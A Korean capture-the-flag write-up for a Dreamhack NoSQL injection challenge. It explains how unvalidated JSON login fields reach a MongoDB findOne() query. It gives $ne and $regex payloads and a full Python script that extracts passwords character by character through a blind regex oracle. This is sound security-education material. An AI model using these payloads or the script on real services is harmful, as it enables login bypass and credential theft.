# Not-only

[문제 링크](https://dreamhack.io/wargame/challenges/1619)

## 문제 분석

```javascript
app.use(express.urlencoded({ extended: false }));
app.use(express.json());
```

```javascript
const express = require('express');
const router = express.Router();
const path = require('path');

const mongoose = require('mongoose');
mongoose.connect('mongodb://localhost/main', { useNewUrlParser: true, useUnifiedTopology: true });
const db = mongoose.connection;

router.post('/', (req, res) => {
    const uid = req.body.uid;
    const upw = req.body.upw;
  
    
    db.collection('user').findOne({
        'uid': uid,
        'upw': upw,
    }, function(err, result){
        if (err){
            res.send('err');
        }else if(result){
            req.session.user = { uid: result['uid'], admin: result['admin']}; 
            res.redirect('/user');
        }else{
            res.redirect('/login');
        }
    });
  });

router.get('/', function(req, res) {
    res.render("login.ejs");
});

module.exports = router;
```

로그인 요청(`POST`)이 들어오면 `req.body.uid`와 `req.body.upw` 값을 꺼내 MongoDB의 `user` 컬렉션에서 `findOne()`을 호출합니다. 일치하는 문서(`result`)가 조회되면 세션(`req.session.user`)을 생성한 뒤 `/user` 경로로 리다이렉트하며, 일치하는 문서가 없으면 `/login` 경로로 리다이렉트합니다.

---

## 취약점 분석

### 1. 타입 검증 부재로 인한 NoSQL Injection

`req.body.uid`와 `req.body.upw`는 문자열 여부나 `$` 연산자 포함 여부를 검사하지 않고 `db.collection('user').findOne()`의 조회 조건 객체에 그대로 전달됩니다.

Express 서버가 `application/json` 본문 파서(`express.json()`)를 사용하거나 `express.urlencoded({ extended: true })`를 사용하는 환경에서는 클라이언트가 단순 문자열 대신 **객체(Object)** 형태로 파라미터를 전송할 수 있습니다. MongoDB는 조회 조건 값으로 `{ $연산자: 값 }` 형태의 객체가 전달되면 이를 문자열 리터럴 비교가 아닌 쿼리 연산자로 해석합니다.

예를 들어 `{"uid": "admin", "upw": {"$ne": ""}}`를 전송하면 비밀번호가 빈 문자열이 아닌 `admin` 문서가 조회되므로 비밀번호를 모른 채 로그인에 성공합니다.

### 2. `$regex` 연산자를 이용한 Blind NoSQL Injection

단순 로그인 우회를 넘어 실제 저장된 비밀번호(플래그) 문자열을 알아내야 하는 경우, MongoDB의 정규표현식 연산자인 **`$regex`**를 활용할 수 있습니다.

```json
{
  "uid": "admin",
  "upw": { "$regex": "^DH" }
}
```

위 요청이 전달되면 MongoDB는 `uid`가 `"admin"`이면서 `upw`가 `"DH"`로 시작하는 문서를 탐색합니다.

* **조건이 참인 경우**: `findOne()`이 문서를 반환하므로 `/user` 페이지로 리다이렉트되며, 응답 본문에 로그인 성공 메시지(`Welcome`)가 포함됩니다.
* **조건이 거짓인 경우**: `result`가 `null`이 되어 `/login` 페이지로 리다이렉트됩니다.

이 응답 차이를 오라클(Oracle)로 삼아 시작 앵커(`^`) 뒤에 문자를 한 글자씩 대입하면 전체 비밀번호 문자열을 한 글자씩 복원할 수 있습니다.

---

## 익스플로잇

### 공격 순서

1. `Content-Type: application/json` 헤더를 지정하여 `req.body.upw`가 객체로 파싱되도록 구성합니다.
2. 대상 계정 목록(`users`)을 순회하면서 `upw`에 `{"$regex": f"^{pw}{j}"}` 페이로드를 담아 `/login` 엔드포인트에 `POST` 요청을 보냅니다.
3. 리다이렉트된 응답 본문에 `"Welcome"` 문자열이 포함되면 해당 문자 `j`를 `pw`에 이어 붙이고 다음 자리 문자를 탐색합니다.
4. 모든 후보 문자에 대해 매칭이 더 이상 발생하지 않으면 해당 계정의 비밀번호 탐색을 종료하고 다음 계정으로 넘어갑니다.

### 익스플로잇 코드

작성한 자동화 Python 스크립트는 다음과 같습니다.

```python
import requests
import string
from tqdm import tqdm

url = "http://host3.dreamhack.games:[포트]/login"
headers = {"Content-Type": "application/json"}

wordlist = string.ascii_letters + string.digits + "{" + "}"
users = ["hack", "apple", "melon", "testuser", "admin", "aaaa", "cream", "berry", "ice", "panda"]

for i in users:
    print(i)
    pw = ""
    flag = True
    while True:
        for j in tqdm(wordlist):
            flag = True
            # $regex 연산자와 시작 앵커(^)를 이용해 한 글자씩 일치 여부를 확인함
            json = {"uid": f"{i}", "upw": {"$regex": f"^{pw}{j}"}}
            response = requests.post(url, headers=headers, json=json)
            if "Welcome" in response.text:
                pw += j
                print(f"[+] {i}: {pw}")
                flag = False
                break
        if flag == True:
            break
```

스크립트를 실행하면 각 계정의 `upw` 값이 한 글자씩 복원되며, 플래그가 저장된 계정의 전체 문자열을 출력합니다.

---
